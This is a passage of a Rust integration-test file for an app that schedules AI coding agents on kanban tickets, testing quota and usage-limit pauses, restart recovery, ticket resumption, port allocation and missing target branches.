    h.set_board(&p.id, |s| s.max_parallel = 1);
    h.set_settings(|s| s.auto_resume = false);
    let a = h
        .core
        .ticket_create(&p.id, draft("Atteindre la limite", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Ensuite [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&a.id, "blocked by the limit", |t| t.blocked.is_some())
        .await;
    assert_eq!(
        h.ticket(&a.id).blocked.as_deref(),
        Some("Erreur : limite d'usage atteinte")
    );
    // As with an API key: no quota window is known, only the pause after the limit holds.
    h.core.update_usage(|u| {
        let main = u.account_mut("principal");
        main.meters.clear();
    });
    h.core.pause_tick();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    let pause = h.pauses().last().cloned().unwrap();
    assert_eq!(
        (&pause["reason"], &pause["pct"]),
        (&json!("limit"), &Value::Null)
    );
    // Set 30 minutes after the limit was met, less what the test took since: ten minutes at the
    // most, however loaded the machine (it is no clock to measure the pause by).
    let until = pause["until"].as_i64().unwrap();
    let left = until - now_ms();
    assert!(
        (LIMIT_PAUSE_MS - 10 * 60_000..=LIMIT_PAUSE_MS).contains(&left),
        "{left}"
    );
    // Not before its 30 minutes are over: a minute short of them, it still holds.
    h.pause_tick_at(until - 60_000);
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    h.pause_tick_at(until + 1_000);
    h.wait_ticket(&b.id, "started after the pause", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

#[tokio::test]
async fn nothing_starts_while_a_window_is_used_past_the_threshold_until_it_reads_under_it() {
    let h = harness("tk-quota-window");
    let (p, _) = h.project(false).await;
    // A process to read the quotas from: the fake CLI's are well under any threshold.
    h.agent_that_worked(&p.id).await;
    h.set_settings(|s| s.quota_pause = 95);
    let end = now_ms() + 3_600_000;
    let week = Some(RateWindow {
        pct: 96.0,
        resets_at: Some(end),
    });
    h.record_usage("principal", Reading::claude((None, week)))
        .await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    let u = h
        .core
        .ticket_create(&p.id, draft("Patienter aussi [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    assert_eq!(h.ticket(&u.id).column, Column::Todo);
    assert_eq!(
        h.pauses(),
        [
            json!({ "reason": "window", "minutes": 10080, "pct": 96.0, "until": end + RESUME_MARGIN_MS })
        ]
    );
    // Launched by hand ("Lancer", the autopilot off), it starts: « Pause au-delà du quota » holds
    // back the autopilot alone (the user, 2026-10-28).
    h.set_board(&p.id, |s| s.autopilot = false);
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "started by hand past the threshold", |t| {
        t.column != Column::Todo
    })
    .await;
    // Its agent read the fake CLI's quota, well under: the window past the threshold again.
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    h.record_usage("principal", Reading::claude((None, week)))
        .await;
    // The autopilot on again, the other one still waits for the window.
    h.set_board(&p.id, |s| s.autopilot = true);
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&u.id).column, Column::Todo);
    // Read under it, the tickets go by themselves.
    h.core.refresh_usage().await;
    h.wait_ticket(&u.id, "started under the threshold", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

#[tokio::test]
async fn a_window_past_the_threshold_holds_nothing_back_once_it_ends() {
    let h = harness("tk-quota-window-end");
    let (p, _) = h.project(false).await;
    // Ended already, and the margin after it: it holds nothing back.
    let ended = Some(RateWindow {
        pct: 100.0,
        resets_at: Some(now_ms() - RESUME_MARGIN_MS - 1_000),
    });
    h.record_usage("principal", Reading::claude((ended, None)))
        .await;
    let a = h
        .core
        .ticket_create(&p.id, draft("Tout de suite [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&a.id, "to test", |t| t.column == Column::Review)
        .await;
    // Under the threshold (the default 100 %): nothing holds either.
    let under = Some(RateWindow {
        pct: 96.0,
        resets_at: Some(now_ms() + 3_600_000),
    });
    h.record_usage("principal", Reading::claude((under, None)))
        .await;
    let b = h
        .core
        .ticket_create(&p.id, draft("Aussi [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&b.id, "to test", |t| t.column == Column::Review)
        .await;
    assert!(h.pauses().is_empty(), "{:?}", h.pauses());
    // Used up until an hour from now: the next one waits for its end (every place free), then
    // goes by itself.
    let end = now_ms() + 3_600_000;
    let full = Some(RateWindow {
        pct: 100.0,
        resets_at: Some(end),
    });
    h.record_usage("principal", Reading::claude((full, None)))
        .await;
    let c = h
        .core
        .ticket_create(&p.id, draft("Ensuite [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&c.id).column, Column::Todo);
    assert_eq!(h.pauses().last().unwrap()["reason"], "window");
    // Just past its end, a clock a little ahead of the server's would start it into the limit:
    // it waits the margin an agent's resume waits.
    h.pause_tick_at(end + 1_000);
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&c.id).column, Column::Todo);
    h.pause_tick_at(end + RESUME_MARGIN_MS + 1_000);
    h.wait_ticket(&c.id, "started once the window ended", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

/// The app stopped and started again on the same data: what recovery and the first pass do.
fn restart(
    h: &Harness,
) -> (
    Arc<Core<tauri::test::MockRuntime>>,
    tauri::App<tauri::test::MockRuntime>,
) {
    h.core.save_now();
    let app = mock_app();
    let (re, _rx) = Core::load(app.handle().clone(), h.core.data.clone());
    re.recover_tickets();
    (re, app)
}

/// No scheduling pass of `core` is queued or running.
async fn passes_over(core: &Core<tauri::test::MockRuntime>) {
    for _ in 0..750 {
        if core.passes_queued.load(Ordering::SeqCst) == 0 {
            return;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("timed out waiting for the passes to end");
}

async fn wait_started(core: &Core<tauri::test::MockRuntime>, id: &str) {
    for _ in 0..750 {
        if core.ticket(id).unwrap().column != Column::Todo {
            return;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("timed out waiting for the ticket to start");
}

#[tokio::test]
async fn a_quota_window_read_before_a_restart_still_holds_the_tickets_back_until_lifted() {
    let h = harness("tk-quota-restart");
    let (p, _) = h.project(false).await;
    // Used up until tomorrow, as last read (with an API key, no reading comes again); an ended
    // window is not kept.
    let end = now_ms() + 86_400_000;
    let week = Some(RateWindow {
        pct: 100.0,
        resets_at: Some(end),
    });
    let ended = Some(RateWindow {
        pct: 100.0,
        resets_at: Some(now_ms() - RESUME_MARGIN_MS - 1_000),
    });
    h.record_usage("principal", Reading::claude((ended, week)))
        .await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    let (re, _app) = restart(&h);
    passes_over(&re).await;
    assert_eq!(re.ticket(&t.id).unwrap().column, Column::Todo);
    assert_eq!(
        re.autopilot_pause().map(|p| (p.reason, p.until)),
        Some((PauseReason::Window, end + RESUME_MARGIN_MS))
    );
    assert_eq!(re.usage.lock().five_hour(), None);
    re.autopilot_resume();
    wait_started(&re, &t.id).await;
}

#[tokio::test]
async fn the_pause_after_a_usage_limit_holds_across_a_restart_until_its_end() {
    let h = harness("tk-quota-restart-limit");
    let (p, _) = h.project(false).await;
    h.core.pause_after_limit("principal");
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    let (re, _app) = restart(&h);
    passes_over(&re).await;
    assert_eq!(re.ticket(&t.id).unwrap().column, Column::Todo);
    assert_eq!(
        re.autopilot_pause().map(|p| p.reason),
        Some(PauseReason::Limit)
    );
    re.clock_ahead
        .store(LIMIT_PAUSE_MS + 1_000, Ordering::SeqCst);
    re.pause_tick();
    wait_started(&re, &t.id).await;
}

#[tokio::test]
async fn a_pass_under_way_starts_no_more_tickets_once_the_autopilot_pauses() {
    let h = harness("tk-quota-mid-pass");
    let (p, _) = h.project(false).await;
    // Every ticket's worktree setup waits for the test's go: the pass stays on its first start.
    h.set_worktree_steps(
        &p.id,
        vec![wt_step(
            r#"node -e "const fs = require('fs'); const go = require('path').join(process.env.ESCOUADE_PROJECT_DIR, '..', 'go'); setInterval(() => { if (fs.existsSync(go)) process.exit(0) }, 50); setTimeout(() => process.exit(1), 20000)""#,
            "",
        )],
        vec![],
    );
    h.set_board(&p.id, |s| s.autopilot = false);
    let a = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Deux [ok]", &[], 5))
        .await
        .unwrap();
    // Both are to start in the same pass.
    h.set_board(&p.id, |s| s.autopilot = true);
    h.wait("the first one setting its worktree up", |h| {
        h.ticket(&a.id)
            .agent_id
            .is_some_and(|x| h.view(&x).setup.is_some())
    })
    .await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    // Meanwhile another ticket meets the usage limit with no resume: the autopilot pauses.
    h.core.pause_after_limit("principal");
    std::fs::write(h.dir.join("go"), "").unwrap();
    h.wait_ticket(&a.id, "to test", |t| t.column == Column::Review)
        .await;
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
}

#[tokio::test]
async fn a_ticket_whose_automatic_resume_cannot_be_sent_is_blocked() {
    let h = harness("tk-quota-fail");
    let (p, _) = h.project(false).await;
    let a = h
        .core
        .ticket_create(&p.id, draft("Atteindre la limite", &[], 5))
        .await
        .unwrap();
    h.wait_resume_planned(&a.id).await;
    let id = h.ticket(&a.id).agent_id.unwrap();
    // Its process gone and Claude Code nowhere: "continue" cannot be sent.
    if let Some(proc) = h.core.agent(&id).unwrap().lock().detach() {
        proc.kill();
    }
    h.lose_claude();
    h.core.agent(&id).unwrap().lock().meta.resume_at = Some(now_ms() - 1_000);
    h.core.resume_due().await;
    assert_eq!(
        h.ticket(&a.id).blocked.as_deref(),
        Some(no_claude().as_str())
    );
    assert!(h
        .alerts()
        .iter()
        .any(|x| x.ends_with(&format!("DEM-1 bloqué : {}", no_claude()))));
}

#[tokio::test]
async fn an_old_agents_turn_never_moves_its_ticket() {
    let h = harness("tk-stale-turn");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Relancé", &["Un"], 5))
        .await
        .unwrap();
    let old = h
        .core
        .create_agent_with(
            &p.id,
            AgentOptions {
                ticket_id: Some(t.id.clone()),
                ..Default::default()
            },
        )
        .await
        .unwrap()
        .meta
        .id;
    // The ticket started again with another agent.
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.iteration = 1;
            t.agent_id = Some("nouveau".into());
            Ok(())
        })
        .unwrap();
    let report = TurnEnd::Finished(
        "Fini.\n\n```escouade\n{\"criteres\": [{\"n\": 1, \"ok\": true}]}\n```".into(),
    );
    h.core.turn_ended(&old, report.clone()).await;
    h.core.turn_ended(&old, TurnEnd::Interrupted).await;
    let now = h.ticket(&t.id);
    assert_eq!(
        (now.column, now.iteration, now.criteria[0].ok, now.blocked),
        (Column::Doing, 1, false, None)
    );
    assert!(h.alerts().is_empty(), "{:?}", h.alerts());
    // Its own agent's turn moves it.
    h.core
        .edit_ticket(&t.id, |t| {
            t.agent_id = Some(old.clone());
            Ok(())
        })
        .unwrap();
    h.core.turn_ended(&old, report).await;
    assert_eq!(h.ticket(&t.id).column, Column::Review);
}

#[tokio::test]
async fn tickets_started_together_get_ports_of_their_own() {
    let h = harness("tk-ports");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let a = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Deux [ok]", &[], 5))
        .await
        .unwrap();
    // Both start in the same pass.
    h.set_board(&p.id, |s| s.autopilot = true);
    h.wait("both started", |h| {
        h.ticket(&a.id).agent_id.is_some() && h.ticket(&b.id).agent_id.is_some()
    })
    .await;
    let (pa, pb) = (
        h.agent_of(&a.id).port_base.unwrap(),
        h.agent_of(&b.id).port_base.unwrap(),
    );
    assert_ne!(pa, pb);
    // A block is taken as soon as it is reserved, before any agent holds it.
    let x = h.core.reserve_ports().unwrap();
    let y = h.core.reserve_ports().unwrap();
    assert!(x != y && ![pa, pb].contains(&x) && ![pa, pb].contains(&y));
    h.core.unreserve_ports(Some(x));
    h.core.unreserve_ports(Some(y));
}

#[tokio::test]
async fn a_title_with_quotes_percents_and_ampersands_still_starts_its_agent() {
    let h = harness("tk-quoting");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(
            &p.id,
            draft("Gérer « % & \" » [ok]", &["Les 100 % passent"], 5),
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let argv = h.launches(&h.worktree_of(&t.id)).pop().unwrap();
    assert!(
        argv.iter().any(|x| x.contains("« Gérer « % & \" » [ok] »")),
        "{argv:?}"
    );
}

#[tokio::test]
async fn a_ticket_agent_gives_its_launch_recipe_in_its_report() {
    let h = harness("tk-recipe");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Page [ok] [recette]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    h.wait("recipe kept", |h| h.agent_of(&t.id).recipe.is_some())
        .await;
    let agent = h.agent_of(&t.id);
    let recipe = agent.recipe.unwrap();
    // On the ports its protocol reserved for it.
    let web = agent.port_base.unwrap() + 1;
    assert_eq!(
        (
            recipe.processes[0].name.as_str(),
            recipe.processes[0].url.as_str(),
            recipe.open.as_str()
        ),
        (
            "web",
            format!("http://localhost:{web}").as_str(),
            format!("http://localhost:{web}/fonction").as_str()
        )
    );
}

// ---------- recovery at startup and manual management ----------

#[tokio::test]
async fn a_ticket_whose_turn_the_app_cut_asks_its_agent_to_go_on_at_the_next_start() {
    let h = harness("tk-restart");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Long travail [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    // Another ticket was being validated when the app stopped.
    h.core.tickets.write().push(Ticket {
        id: "t2".into(),
        project_id: p.id.clone(),
        key: "DEM-9".into(),
        column: Column::Review,
        step: Some("Merge…".into()),
        conflict: true,
        ..Default::default()
    });
    h.core.shutdown();
    let app = mock_app();
    let (re, _rx) = Core::load(app.handle().clone(), h.core.data.clone());
    let v = re.ticket("t2").unwrap();
    assert_eq!(
        (v.column, v.step.clone(), v.blocked.as_deref(), v.conflict),
        (Column::Review, None, Some("Validation interrompue"), false)
    );
    assert_eq!(*re.cut_turns.lock(), std::slice::from_ref(&aid));
    re.recover_tickets();
    let asked = |re: &Core<tauri::test::MockRuntime>| {
        user_texts(re, &aid).iter().any(|text| {
            text.starts_with("L'app a redémarré pendant ton travail sur DEM-1 : reprends")
        })
    };
    for _ in 0..750 {
        if asked(&re) {
            // Taken once: a second call finds nothing cut.
            assert!(re.cut_turns.lock().is_empty());
            return;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("the agent was not asked to go on");
}

#[tokio::test]
async fn a_turn_the_apps_stop_cuts_is_no_error_of_the_agent_and_is_saved_running() {
    let h = harness("tk-quit-cut");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Long travail [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    let proc = h.core.agent(&aid).unwrap().lock().proc.clone().unwrap();
    h.core.shutdown();
    h.wait("its process gone", |_| !proc.is_alive()).await;
    // Its exit is handled right after: given the time, it does not turn the cut turn into an error.
    for _ in 0..25 {
        tokio::time::sleep(Duration::from_millis(20)).await;
        assert_eq!(h.agent(&aid).status, AgentStatus::Running);
    }
    assert!(
        !h.items(&aid).iter().any(|i| i["kind"] == "notice"),
        "{:?}",
        h.items(&aid)
    );
    // Saved again after that exit, it is still a cut turn.
    h.core.save_now();
    let app = mock_app();
    let (re, _rx) = Core::load(app.handle().clone(), h.core.data.clone());
    assert_eq!(*re.cut_turns.lock(), [aid]);
}

#[tokio::test]
async fn an_interrupted_ticket_is_blocked_until_taken_up_again() {
    let h = harness("tk-interrupt");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Long travail [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    h.core.interrupt(&aid).await.unwrap();
    h.wait_ticket(&t.id, "blocked", |t| t.blocked.is_some())
        .await;
    assert_eq!(h.ticket(&t.id).blocked.as_deref(), Some("Interrompu"));
    h.core.ticket_resume(&t.id).await.unwrap();
    assert_eq!(h.ticket(&t.id).blocked, None);
    h.wait_sent(
        &h.worktree_of(&t.id),
        "Reprends le ticket DEM-1 là où tu en étais, puis termine par le bilan.",
    )
    .await;
    // Taken up, it is no longer blocked: a second click is refused, as for a ticket not under way.
    assert!(h.core.ticket_resume(&t.id).await.is_err());
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Review;
            t.blocked = Some("Validation interrompue".into());
            Ok(())
        })
        .unwrap();
    assert!(h.core.ticket_resume(&t.id).await.is_err());
    assert!(h.core.ticket_resume("inconnu").await.is_err());
}

#[tokio::test]
async fn resuming_a_ticket_whose_agent_never_got_its_first_message_sends_it() {
    let h = harness("tk-resume-first");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                description: "Contexte : l'API publique.".into(),
                images: Some(vec![new_image("schema.png", "image/png", PNG)]),
                ..draft("Limiter", &["5 essais par IP"], 5)
            },
        )
        .await
        .unwrap();
    // Its start failed once the agent was made, before its first message.
    let a = h
        .core
        .create_agent_with(&p.id, AgentOptions::default())
        .await
        .unwrap()
        .meta
        .id;
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.iteration = 1;
            t.agent_id = Some(a.clone());
            t.blocked = Some(no_claude());
            Ok(())
        })
        .unwrap();
    h.core.ticket_resume(&t.id).await.unwrap();
    h.wait_sent(&r, "Ticket DEM-1 : Limiter").await;
    let first = h.last_sent(&r);
    assert!(
        first.contains("Contexte : l'API publique.")
            && first.contains("1. 5 essais par IP")
            && first.contains("Boucle 1/5"),
        "{first}"
    );
    // With its images, and what they are for.
    let content = h.stdin_messages(&r).last().unwrap()["message"]["content"].clone();
    assert_eq!(content[0]["source"]["data"], b64(PNG), "{content}");
    assert!(
        first.contains("L’image jointe illustre le ticket."),
        "{first}"
    );
}

#[tokio::test]
async fn resuming_a_ticket_whose_agent_is_gone_starts_it_again() {
    let h = harness("tk-resume-gone");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Repartir [ok]", &[], 5))
        .await
        .unwrap();
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.iteration = 2;
            t.agent_id = Some("disparu".into());
            t.blocked = Some("Interrompu".into());
            Ok(())
        })
        .unwrap();
    h.core.ticket_resume(&t.id).await.unwrap();
    // Even with the autopilot off: "Reprendre" asked for it.
    h.wait_ticket(&t.id, "started again to test", |t| {
        t.column == Column::Review
    })
    .await;
    assert_ne!(h.ticket(&t.id).agent_id.as_deref(), Some("disparu"));
}

#[tokio::test]
async fn archiving_or_deleting_the_agent_of_a_ticket_sends_it_back_to_do() {
    let h = harness("tk-archive");
    let (p, _) = h.project(false).await;
    let a = h
        .core
        .ticket_create(&p.id, draft("Premier [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &a.id).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    h.core.archive_agent(&aid, true).await.unwrap();
    let t = h.ticket(&a.id);
    assert_eq!(
        (t.column, t.agent_id.clone(), t.iteration),
        (Column::Todo, None, 0)
    );
    assert_eq!(h.agent(&aid).port_base, None);
    // The same from "À tester", for a deleted agent.
    let b = h
        .core
        .ticket_create(&p.id, draft("Second [ok]", &[], 5))
        .await
        .unwrap();
    h.core.ticket_start(&b.id).unwrap();
    h.wait_ticket(&b.id, "to test", |t| t.column == Column::Review)
        .await;
    let bid = h.ticket(&b.id).agent_id.unwrap();
    h.core.delete_agent(&bid, true).await.unwrap();
    let t = h.ticket(&b.id);
    assert_eq!(
        (t.column, t.agent_id.clone(), t.review_at),
        (Column::Todo, None, None)
    );
    assert!(t.criteria.iter().all(|c| !c.ok));
}

#[tokio::test]
async fn a_ticket_sent_back_to_do_and_started_again_gives_its_images_to_its_new_agent() {
    let h = harness("tk-images-again");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![new_image("capture.png", "image/png", PNG)]),
                ..draft("Corriger le bouton [ok]", &["Il est bleu"], 5)
            },
        )
        .await
        .unwrap();
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let first_agent = h.ticket(&t.id).agent_id.unwrap();
    // The first agent got the image with its first message.
    let wt = h.worktree_of(&t.id);
    let content = h.stdin_messages(&wt)[0]["message"]["content"].clone();
    assert_eq!(content[0]["source"]["data"], b64(PNG), "{content}");
    let sent_before = h.stdin_messages(&wt).len();
    // Its agent deleted, the ticket is back to do with its images as it had them.
    let images = h.ticket(&t.id).images;
    assert_eq!(images.len(), 1);
    h.core.delete_agent(&first_agent, true).await.unwrap();
    let back = h.ticket(&t.id);
    assert_eq!((back.column, back.agent_id.clone()), (Column::Todo, None));
    assert_eq!(back.images, images);
    assert_eq!(
        files_of(&h.core.data.ticket_dir(&t.id)),
        [images[0].file.clone()]
    );
    // Started again: a new agent, which gets the image with its first message as well.
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test again", |t| {
        t.column == Column::Review && t.agent_id.as_deref() != Some(first_agent.as_str())
    })
    .await;
    let again = h.worktree_of(&t.id);
    // The fake CLI logs by folder: the new agent's worktree may be the first one's.
    let skip = if again == wt { sent_before } else { 0 };
    let sent = h.stdin_messages(&again);
    let content = sent[skip]["message"]["content"].clone();
    assert_eq!(
        content[0],
        json!({ "type": "image", "source": { "type": "base64", "media_type": "image/png", "data": b64(PNG) } }),
        "{content}"
    );
    assert_eq!(content.as_array().map(Vec::len), Some(2), "{content}");
    let text = content[1]["text"].as_str().unwrap();
    assert!(
        text.starts_with("Ticket DEM-1 : Corriger le bouton")
            && text.contains("L’image jointe illustre le ticket."),
        "{text}"
    );
}

#[tokio::test]
async fn archiving_a_ticket_agent_mid_turn_neither_blocks_its_ticket_nor_alerts() {
    let h = harness("tk-archive-quiet");
    let (p, _) = h.project(false).await;
    // The stopped turn's end is read before the archive goes on.
    let t = h
        .core
        .ticket_create(&p.id, draft("Long [lent] [fin-d-abord]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    h.core.archive_agent(&aid, true).await.unwrap();
    // Its turn ended as a stop, not as an error of the agent.
    let turns: Vec<_> = h
        .items(&aid)
        .into_iter()
        .filter(|i| i["kind"] == "turn")
        .collect();
    assert!(
        turns.len() == 1 && turns[0]["interrupted"] == true && turns[0]["isError"] == false,
        "{turns:?}"
    );
    h.stays_quiet().await;
    let t = h.ticket(&t.id);
    assert_eq!((t.column, t.blocked), (Column::Todo, None));
}

#[tokio::test]
async fn a_ticket_stopped_mid_start_goes_back_to_do_at_the_next_start() {
    let h = harness("tk-recover-start");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let mut ids = Vec::new();
    for title in ["Sans agent", "Jamais lancé", "Agent disparu", "Bloqué"] {
        let t = h
            .core
            .ticket_create(&p.id, draft(title, &["Un"], 5))
            .await
            .unwrap();
        ids.push(t.id);
    }
    let mut made = Vec::new();
    for ticket in &ids[..2] {
        let a = h
            .core
            .create_agent_with(
                &p.id,
                AgentOptions {
                    ticket_id: Some(ticket.clone()),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
        made.push(a.meta.id);
    }
    // The first one made, but the app stopped before its ticket knew it; the second known to its
    // ticket, but stopped before its first message.
    let (orphan, never) = (made[0].clone(), made[1].clone());
    let agents = [None, Some(never.clone()), Some("disparu".to_string()), None];
    for (id, agent) in ids.iter().zip(agents) {
        h.core
            .edit_ticket(id, |t| {
                t.column = Column::Doing;
                t.iteration = 1;
                t.started_at = Some(1);
                t.criteria[0].ok = true;
                t.agent_id = agent;
                Ok(())
            })
            .unwrap();
    }
    // A blocked one shows why, and waits for "Reprendre".
    h.core
        .edit_ticket(&ids[3], |t| {
            t.blocked = Some(no_claude());
            Ok(())
        })
        .unwrap();
    {
        // No scheduling pass runs meanwhile: what recovery left is seen before anything starts.
        let _pass = h.core.board_lock.lock().await;
        h.core.recover_tickets();
        for id in &ids[..3] {
            let t = h.ticket(id);
            assert_eq!(
                (
                    t.column,
                    t.agent_id.clone(),
                    t.iteration,
                    t.started_at,
                    t.criteria[0].ok,
                    t.forced
                ),
                (Column::Todo, None, 0, None, false, true),
                "{}",
                t.title
            );
        }
        let blocked = h.ticket(&ids[3]);
        assert_eq!(
            (blocked.column, blocked.blocked.as_deref()),
            (Column::Doing, Some(no_claude().as_str()))
        );
    }
    h.wait("the agents made for them archived", |h| {
        h.agent(&orphan).archived && h.agent(&never).archived
    })
    .await;
    // They were under way: they start again, even with the autopilot off.
    for id in &ids[..3] {
        h.wait_ticket(id, "started again to test", |t| t.column == Column::Review)
            .await;
        let agent = h.ticket(id).agent_id;
        assert!(
            ![Some(orphan.clone()), Some(never.clone())].contains(&agent),
            "{agent:?}"
        );
    }
}

#[tokio::test]
async fn a_ticket_under_way_whose_agent_sits_idle_is_asked_to_go_on_at_the_next_start() {
    let h = harness("tk-recover-idle");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Coincé", &["Un"], 5))
        .await
        .unwrap();
    // Its turn ended, but the app stopped before reading it: nothing would move it again.
    let a = h.agent_that_worked(&p.id).await;
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.iteration = 1;
            t.agent_id = Some(a.clone());
            Ok(())
        })
        .unwrap();
    assert!(h.core.cut_turns.lock().is_empty());
    h.core.recover_tickets();
    h.wait_sent(
        &r,
        "L'app a redémarré pendant ton travail sur DEM-1 : reprends là où tu en étais",
    )
    .await;
    // One waiting for its quota is left to its automatic resume.
    let u = h
        .core
        .ticket_create(&p.id, draft("Quota", &["Un"], 5))
        .await
        .unwrap();
    let b = h.agent_that_worked(&p.id).await;
    h.core.agent(&b).unwrap().lock().meta.resume_at = Some(now_ms() + 3_600_000);
    h.core
        .edit_ticket(&u.id, |t| {
            t.column = Column::Doing;
            t.iteration = 1;
            t.agent_id = Some(b.clone());
            Ok(())
        })
        .unwrap();
    let restarts = |h: &Harness| {
        user_texts(&h.core, &a)
            .iter()
            .filter(|x| x.starts_with("L'app a redémarré"))
            .count()
    };
    let before = restarts(&h);
    h.core.recover_tickets();
    // Asked along with the other one, it would have been by now.
    h.wait("the idle one asked again", |h| restarts(h) > before)
        .await;
    h.wait_board_idle().await;
    assert_eq!(user_texts(&h.core, &b), ["Bonjour"]);
    assert!(h.agent(&b).resume_at.is_some());
}

/// The issues of the project's board the window was told, in order (None: cleared).
fn board_issues(h: &Harness, project_id: &str) -> Vec<Option<String>> {
    h.events
        .lock()
        .iter()
        .filter(|e| e["type"] == "boardIssue" && e["projectId"] == project_id)
        .map(|e| e["issue"].as_str().map(str::to_string))
        .collect()
}

#[tokio::test]
async fn no_ticket_starts_while_the_target_branch_is_missing() {
    let h = harness("tk-no-target");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.target = "disparue".into());
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.core.schedule_now().await;
    h.wait_board_idle().await;
    // Nothing made, nothing blocked: the ticket waits for its target.
    let waiting = h.ticket(&t.id);
    assert_eq!(
        (waiting.column, waiting.agent_id, waiting.blocked),
        (Column::Todo, None, None)
    );
    assert_eq!(git(&r, &["branch", "--list", "ticket/*"]), "");
    assert!(h.alerts().is_empty(), "{:?}", h.alerts());
    // The window is told why, once.
    let missing = "Branche cible disparue introuvable — aucun ticket ne démarre";
    assert_eq!(board_issues(&h, &p.id), [Some(missing.to_string())]);
    assert_eq!(
        h.core.board_issues.lock().get(&p.id).map(String::as_str),
        Some(missing)
    );
    // Another target chosen in the settings: the ticket starts.
    h.set_board(&p.id, |s| s.target = "main".into());
    h.wait_ticket(&t.id, "started once its target exists", |t| {
        t.column == Column::Review
    })
    .await;
    assert!(!h.core.board_issues.lock().contains_key(&p.id));
    assert_eq!(board_issues(&h, &p.id), [Some(missing.to_string()), None]);
}

/// Principal, the only account, kept to `projects` (« Réservé aux projets »).
fn principal_reserved_to(h: &Harness, projects: &[&str]) {
    let principal = h.core.settings.read().accounts[0].clone();
    h.core
        .update_claude_account(Account {
            projects: projects.iter().map(|p| p.to_string()).collect(),
            ..principal
        })
        .unwrap();
}

#[tokio::test]
